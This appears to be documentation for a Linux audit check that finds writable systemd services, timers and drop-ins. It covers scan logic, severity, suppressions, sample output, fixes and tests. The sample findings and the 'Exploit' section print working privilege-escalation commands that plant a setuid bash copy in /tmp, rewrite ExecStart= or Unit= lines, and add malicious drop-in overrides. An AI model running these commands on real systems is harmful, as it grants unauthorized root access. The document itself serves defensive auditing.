# T-08 — Writable systemctl service files

ATT&CK: T1543.002. Package: `checks/pkg/systemctlservices`.

## What it looks for

`scan` lists the entries of `/etc/systemd/system`, `/usr/lib/systemd/system` and
`/lib/systemd/system` (in that order, first name wins — so an `/etc` override is
scanned instead of the vendor copy) and handles two suffixes:

**`*.service`** (`unitFindings`):

1. The unit file is read. Drop-ins are collected by `dropIns` the way systemd applies
   them: `<name>.d/*.conf` is read from **every** directory on the drop-in search path
   (`dropInDirs`, highest priority first: `/etc/systemd/system`, `/run/systemd/system`,
   `/usr/local/lib/systemd/system`, `/usr/lib/systemd/system`, `/lib/systemd/system`),
   not only the directory the unit was found in. A file name in a higher-priority
   directory masks the same name lower down, and the surviving files are applied in
   file-name order. So `/etc/systemd/system/<unit>.d/override.conf` (what
   `systemctl edit` writes) applies to a vendor unit in `/usr/lib/systemd/system`.
   Each drop-in's text is appended to the unit, so its `User=` or `Exec*` lines count.
2. **Every drop-in file** is checked with `t.WritableFor(perm, "root", "is a systemd
   drop-in for <unit>; rewrite its ExecStart= or User=")`. The victim is `root` because
   whoever writes a drop-in also chooses `User=`.
3. The **victim** is the **last** `User=` assignment in the merged text, as in systemd
   (`^[ \t]*User[ \t]*=[ \t]*([^\s#;]*)`, multi-line). An empty `User=` resets the
   victim to root. The pattern stays on one line, so a bare `User=` never takes its
   value from the next line. A commented `#User=` does not match. No `User=` means root.
4. **The unit file itself** is checked with `t.WritableFor(perm, victim, "its ExecStart
   runs as <victim>; rewrite it")` — whoever can edit it decides what runs. If the file
   is not writable, its directory is checked with `t.ReplaceableFor` (see *Writable
   directories* below), effect `defines what runs as <victim>; replace the unit file via
   its writable directory`.
5. **Every executed file**: each `Exec*` directive
   (`ExecStart`, `ExecStartPre`, `ExecStartPost`, `ExecReload`, `ExecStop`,
   `ExecStopPost`) has its value taken after the `=` (`execValues`), systemd's
   `-@+!:` prefixes stripped (`stripExecPrefixes`), and `execTargets` returns the
   program when it is an absolute path, plus — when the program's base name is an
   interpreter (`sh`, `bash`, `dash`, `zsh`, `ksh`, `python*`, `perl`, `ruby`,
   `node`, `php`, `env`) — the first absolute argument, i.e. the script it runs.
   Each target is checked with `t.WritableFor(perm, victim, "is executed by <unit> as
   <victim>")`. If the target is not writable, its directory is checked with
   `t.ReplaceableFor`, effect `it is executed by <unit> as <victim>; replace it via its
   writable directory`.
6. **Every drop-in directory** `<dir>/<name>.d` on the drop-in search path that exists
   is checked with `t.CanCreateIn(dir, "root", "is the drop-in directory for <unit>; a
   new .conf here can set ExecStart= and User=")`. A writable one lets someone add a
   new override even when every existing drop-in is read-only.

**Writable directories** (`probe.Target.ReplaceableFor`, shared with T-07). A file
that is not itself writable is still replaceable when someone other than the victim
can rename it out of its directory and create a new file in its place:

- Non-sticky directory: the writers are resolved with `t.Writers(dir, victim)` — world
  write, group write (membership-aware), or a non-root, non-victim owner — and a
  read-only mount clears it.
- Sticky directory (`1777` and similar): only a non-root, non-victim **owner** of the
  directory can replace another account's file, so that is the only writer reported;
  a root-owned sticky directory such as `/tmp` is not a finding.
- Only the file's own (parent) directory is checked, one level.
- A directory finding is produced only when the file itself was not reported writable,
  so one file never yields both.

`t.CanCreateIn` (drop-in directories) is plain `t.WritableFor` on the directory: the
sticky bit restricts renaming and deleting, not creating, so it is no exception there.

Directory findings print a fix line instead of an abuse line:
`chown root:root <dir>; chmod 755 <dir>   # then systemctl daemon-reload`.

**`*.timer`** (`timerFindings`): the timer file itself is checked with
`t.WritableFor(perm, "root", …)`. systemd activates timers as root and a timer has no
`User=`, so rewriting `Unit=` or `OnCalendar=` runs a unit of the attacker's choosing
as root. The triggered service is covered by the `.service` pass.

Writability is always the membership- and mount-aware `t.WritableFor`. Findings are
sorted by path then evidence and passed through `probe.Dedupe`.

## Severity

No T-08 finding sets `Sev`, and none carries GTFOBins capabilities, so
`Finding.Severity()` computes from the victim: **CRITICAL** when the unit runs as root
(including every `.timer`, every writable drop-in and every writable drop-in
directory finding) and **HIGH** when the
effective `User=` names another account.

## Not reported

| Suppression | Where |
|---|---|
| Masked units (symlink to `/dev/null`) and any other non-regular file | `t.StatFile` (`Mode.IsRegular()`) |
| Dangling symlinks and unreadable units — skipped individually, the walk continues | `unitFindings` (`t.Read` error → `nil`) |
| Commented `#User=`/`;`-commented `Exec*` lines | `userLine` anchors on `^[ \t]*User`, `execValues` skips `#`/`;` lines |
| A drop-in masked by a same-named file in a higher-priority directory (neither its content nor its writability is considered) | `dropIns` |
| Drop-in files that do not end in `.conf` | `dropIns` |
| A relative or non-path `ExecStart` value (`ExecStart=true`) | `execTargets` keeps only tokens starting with `/` |
| Arguments and option values of the executed program (only the program and an interpreter's script are stat'ed) | `execTargets` |
| Directory entries in the unit directories are not parsed as units (a `.d` drop-in directory is checked only for writability, step 6) | `entry.IsDir()` |
| A program or unit file in a directory writable only by its victim, root, an admin group or an empty group | `ReplaceableFor` → `t.Writers` |
| A program or unit file in a **sticky** directory owned by root or by the victim (e.g. `/tmp`) | `ReplaceableFor` |
| A directory finding for a file that is already reported writable | `unitFindings` (`else if`) |
| The same unit name found again in a lower-priority directory | `seenUnit` / `seenTimer` |
| Group-write where the group is `root`, the victim's own group, an admin group (`sudo`, `wheel`, `admin`, `root`), or a group with no non-root member | `probe.Target.Writers` / `GroupConfersAccess` |
| Any writable mode on a read-only mount | `probe.Target.Writers` |

## Expected output

### (a1) A root service executes a world-writable program

Input — `/etc/systemd/system/srv.service` (`0644 root:root`) containing
`[Service]` / `ExecStart=/opt/server --port 80`, with `/opt/server` at `0777 root:root`:

```text
[+] T-08 - Writable systemctl service files
[!] /opt/server is writable by any user on the system (0777 root:root)
      severity: CRITICAL
      effect: is executed by srv.service as root
      who:    any user on the system -> root
      abuse:  echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /opt/server   # runs as root on restart
```

```text
true   T-08   Writable systemctl service files
```

```text
  T-08 /opt/server is writable by any user on the system (0777 root:root) -> is executed by srv.service as root
  T-08 severity: CRITICAL
  T-08 who:     any user on the system -> root
  T-08 abuse:   echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /opt/server   # runs as root on restart
       see docs/T-08-writable-systemd-services.md
```

With `User=svc` in the unit the same input reports
`effect: is executed by srv.service as svc`, `who:    any user on the system -> svc`,
`# runs as svc on restart`, and severity **HIGH**.

### (a2) The unit file itself is writable

Input — `/etc/systemd/system/w.service` at `0666 root:root`, no `User=`:

```text
[+] T-08 - Writable systemctl service files
[!] /etc/systemd/system/w.service is writable by any user on the system (0666 root:root)
      severity: CRITICAL
      effect: its ExecStart runs as root; rewrite it
      who:    any user on the system -> root
      abuse:  u=/etc/systemd/system/w.service; new=$(sed 's#^ExecStart=.*#ExecStart=/bin/sh -c "cp /bin/bash /tmp/rb;chmod +s /tmp/rb"#' "$u"); printf '%s\n' "$new" > "$u"   # in-place rewrite via redirect (needs file write, not dir write); then on restart: /tmp/rb -p
```

```text
true   T-08   Writable systemctl service files
```

```text
  T-08 /etc/systemd/system/w.service is writable by any user on the system (0666 root:root) -> its ExecStart runs as root; rewrite it
  T-08 severity: CRITICAL
  T-08 who:     any user on the system -> root
  T-08 abuse:   u=/etc/systemd/system/w.service; new=$(sed 's#^ExecStart=.*#ExecStart=/bin/sh -c "cp /bin/bash /tmp/rb;chmod +s /tmp/rb"#' "$u"); printf '%s\n' "$new" > "$u"   # in-place rewrite via redirect (needs file write, not dir write); then on restart: /tmp/rb -p
       see docs/T-08-writable-systemd-services.md
```

### (a3) A writable drop-in

Input — `/etc/systemd/system/x.service` (`0644 root:root`, `ExecStart=/usr/bin/legit`)
and `/etc/systemd/system/x.service.d/o.conf` at `0666 root:root`. The same applies when
`x.service` itself lives in `/usr/lib/systemd/system`:

```text
[+] T-08 - Writable systemctl service files
[!] /etc/systemd/system/x.service.d/o.conf is writable by any user on the system (0666 root:root)
      severity: CRITICAL
      effect: is a systemd drop-in for x.service; rewrite its ExecStart= or User=
      who:    any user on the system -> root
      abuse:  printf '[Service]\nExecStart=\nExecStart=/bin/sh -c "cp /bin/bash /tmp/rb;chmod +s /tmp/rb"\n' >> /etc/systemd/system/x.service.d/o.conf   # drop-in override; runs as the unit's user on restart
```

```text
true   T-08   Writable systemctl service files
```

### (a4) Run-as user set by a drop-in

Input — `/usr/lib/systemd/system/x.service` with `User=svc` and
`ExecStart=/opt/run.sh` (`/opt/run.sh` at `0777 root:root`), plus
`/etc/systemd/system/x.service.d/override.conf` containing `User=bob`. The last
assignment wins, so the finding names `bob`:

```text
[!] /opt/run.sh is writable by any user on the system (0777 root:root)
      severity: HIGH
      effect: is executed by x.service as bob
      who:    any user on the system -> bob
      abuse:  echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /opt/run.sh   # runs as bob on restart
```

If the drop-in instead contains a bare `User=`, the victim is `root` and the severity
**CRITICAL**.

### (a5) A root service's program in a writable directory

Input — `/etc/systemd/system/app.service` (`0644 root:root`, no `User=`,
`ExecStart=/opt/app/run.sh`); `/opt/app/run.sh` is `0755 root:root`; `/opt/app` is
`0755 app:app` (owned by the app account):

```text
[+] T-08 - Writable systemctl service files
[!] /opt/app/run.sh sits in directory /opt/app writable by its owner app (0755 app:app)
      severity: CRITICAL
      effect: it is executed by app.service as root; replace it via its writable directory
      who:    its owner app -> root
      abuse:  chown root:root /opt/app; chmod 755 /opt/app   # then systemctl daemon-reload
```

```text
true   T-08   Writable systemctl service files
```

With `/opt/app` at `0777 root:root` the scope reads `writable by any user on the
system (0777 root:root)`. With `User=app` in the unit the same `0755 app:app` directory
is not reported (the only writer is the victim).

A writable drop-in directory, e.g. `/etc/systemd/system/x.service.d` at `0777
root:root`, reports `[!] /etc/systemd/system/x.service.d is writable by any user on the
system (0777 root:root)`, `effect: is the drop-in directory for x.service; a new .conf
here can set ExecStart= and User=`, CRITICAL, with the same fix line for that directory.

### (a6) A writable `.timer`

Input — `/etc/systemd/system/backup.timer` at `0664 root:ops` where group `ops` has a
non-root member:

```text
[+] T-08 - Writable systemctl service files
[!] /etc/systemd/system/backup.timer is writable by members of group ops (0664 root:ops)
      severity: CRITICAL
      effect: is a systemd timer activated as root; rewrite its Unit= or OnCalendar to run a unit you control
      who:    members of group ops -> root
      abuse:  u=/etc/systemd/system/backup.timer; new=$(sed 's#^Unit=.*#Unit=evil.service#' "$u"); printf '%s\n' "$new" > "$u"   # in-place rewrite via redirect (needs file write, not dir write); point the timer at a .service whose ExecStart you can write (see T-08)
```

```text
true   T-08   Writable systemctl service files
```

```text
  T-08 /etc/systemd/system/backup.timer is writable by members of group ops (0664 root:ops) -> is a systemd timer activated as root; rewrite its Unit= or OnCalendar to run a unit you control
  T-08 severity: CRITICAL
  T-08 who:     members of group ops -> root
  T-08 abuse:   u=/etc/systemd/system/backup.timer; new=$(sed 's#^Unit=.*#Unit=evil.service#' "$u"); printf '%s\n' "$new" > "$u"   # in-place rewrite via redirect (needs file write, not dir write); point the timer at a .service whose ExecStart you can write (see T-08)
       see docs/T-08-writable-systemd-services.md
```

A file **owned** by a non-root, non-victim account instead of mode-writable renders the
evidence as `is owned by <owner>, who can rewrite it (<mode> <owner:group>)`, and the
`who:` actor becomes `its owner <owner>`.

### (b) Clean host

```text
[+] T-08 - Writable systemctl service files
```

```text
false  T-08   Writable systemctl service files
```

### (c) Error / unavailable

**T-08 never returns `probe.Unavailable`.** Missing unit directories and unreadable
units are skipped silently, so the status is only ever `true`/`false` unless the check
panics, in which case the runner prints:

```text
[error] could not complete: the check panicked: <panic value>
```

```text
error  T-08   Writable systemctl service files
```

## Confirm by hand

```sh
systemctl cat <unit>                       # unit file plus every drop-in actually used
systemctl show -p FragmentPath -p DropInPaths -p User <unit>
ls -l <fragment path> <drop-in paths>
ls -l $(systemctl show -p ExecStart --value <unit> | sed -n 's/.*path=\([^ ;]*\).*/\1/p')
ls -l /etc/systemd/system/*.timer
```

## Exploit

Writable **executed program/script** — append and wait for a restart:
`echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> <target>`, then
`systemctl restart <unit>` (or reboot) and run `/tmp/rb -p`.

Writable **unit file** — rewrite `ExecStart=` with the read-transform-**redirect**
command the finding prints, not `sed -i`. This matters: the common case is a writable
unit file (e.g. `0666`) in a normal, non-writable directory (`/etc/systemd/system`,
`0755`). `sed -i` writes a temp file **in that directory** and renames it over the
original, so it needs *directory* write and fails with
`sed: couldn't open temporary file …: Permission denied`. The `> "$u"` redirect
truncates the existing inode in place and needs only *file* write — exactly what the
finding reports.

Writable **drop-in** — append a `[Service]` section that clears `ExecStart=` and sets a
new one (the printed `printf … >>` command), or set `User=root`; then
`systemctl daemon-reload` and a restart are needed for it to take effect. The writable `.timer` command rewrites `Unit=` the same way, pointing
the timer at a service whose `ExecStart` the attacker controls.

## Fix

`chown root:root` and `chmod 644` every unit file, drop-in and `.timer`; `chmod 755`
(root-owned) every program or script an `Exec*` line runs, the directories holding
them, and every `<unit>.d` drop-in directory. An application directory owned by the
service account must not hold a program that runs as root. Prefer vendor units in `/usr/lib/systemd/system` with overrides via
`systemctl edit` rather than hand-copied files. After fixing, `systemctl daemon-reload`.

## Known limits

- **Units are listed only from `/etc/systemd/system`, `/usr/lib/systemd/system` and
  `/lib/systemd/system`.** Drop-ins are read from the full search path, but a unit that
  exists only in `/run/systemd/system` or `/usr/local/lib/systemd/system` is not scanned.
- **No template or type-wide drop-ins.** `foo@bar.service` does not also read
  `foo@.service.d/`, and `service.d/` (applies to every service) is not read.
- **An `ExecStart=` reset is not honoured.** An empty `ExecStart=` in a drop-in clears
  earlier commands in systemd, but T-08 still checks the cleared programs too (a possible
  extra finding, never a missed one).
- **Only `.service` and `.timer`.** `.socket`, `.path`, `.mount`, `.automount` and
  generator output are not scanned, nor are user units
  (`/etc/systemd/user`, `~/.config/systemd/user`).
- **No line continuations.** An `ExecStart=` split over several lines with trailing
  `\` only has its first line parsed.
- **No `EnvironmentFile=`/specifier expansion** (`%i`, `$VAR`), so a templated or
  variable-driven `ExecStart` target is not resolved; `WorkingDirectory=`,
  `ExecSearchPath=` and relative programs are not followed.
- **One directory level.** Only a file's own parent directory is checked; a writable
  grandparent (e.g. `/opt` for `/opt/app/run.sh`) is not, and neither is a directory
  that would let someone create a missing `<unit>.d`.
- **An unreadable unit directory reads as clean** (`t.Entries` returns nil for both
  "absent" and "permission denied").

## Tests

`systemctlservices_test.go` (24 test functions):

| Test | What it pins |
|---|---|
| `TestCleanServicesPass` | `0755 root:root` ExecStart target reports nothing |
| `TestExecStartWithArguments` | the program is split from its arguments before stat |
| `TestExecStartDashPrefix` | systemd's `-` prefix is stripped |
| `TestExecStartPreIsChecked` | `ExecStartPre` is an executed directive too |
| `TestInterpreterScriptIsChecked` | `/bin/sh /opt/run.sh` flags the script |
| `TestGroupWritableExecIsReported` | `0775 root:bob` names "group bob" |
| `TestCommentedUserLineDoesNotHideRootService` | `#User=nobody` keeps the victim root |
| `TestUserToUserViaService` | `User=svc` reports `-> svc` |
| `TestWorldWritableUnitFile` | the unit file itself is a finding |
| `TestDanglingSymlinkDoesNotStopTheWalk` | a broken unit symlink does not hide later units |
| `TestDropInOverridesUser` | `*.service.d/override.conf` supplies `User=svc` |
| `TestMaskedServiceIsNotAFinding` | symlink to `/dev/null` is ignored |
| `TestWritableTimerUnitIsCritical` | a `0666` `.timer` is CRITICAL |
| `TestReadOnlyTimerIsClean` | a `0644 root:root` `.timer` passes |
| `TestLastUserLineWins` | unit `User=svc`, drop-in `User=bob` → findings name `bob` |
| `TestUserRegexDoesNotCrossLines` | bare `User=` followed by `ExecStart=` → victim `root` |
| `TestEtcDropInForVendorUnit` | `/etc/…/x.service.d/o.conf` applies to `/usr/lib/…/x.service`; its writable `ExecStart` is reported |
| `TestWritableDropInReported` | a `0666` drop-in is a finding |
| `TestExecTargetInWritableDirReported` | `0755 root:root` target in a `0777` dir → reported, evidence names the dir |
| `TestExecTargetInDirOwnedByAppUserReported` | root service, target dir `0755 app:app` → reported as `its owner app` |
| `TestExecTargetInVictimOwnedDirNotReported` | `User=app`, dir `0755 app:app` → clean |
| `TestExecTargetInStickyRootDirNotReported` | target in a `1777 root:root` dir → clean |
| `TestWritableFileSuppressesDirFinding` | file and dir both writable → one finding (the file) |
| `TestWritableDropInDirReported` | `<unit>.d` at `0777` with a `0644` conf → reported |
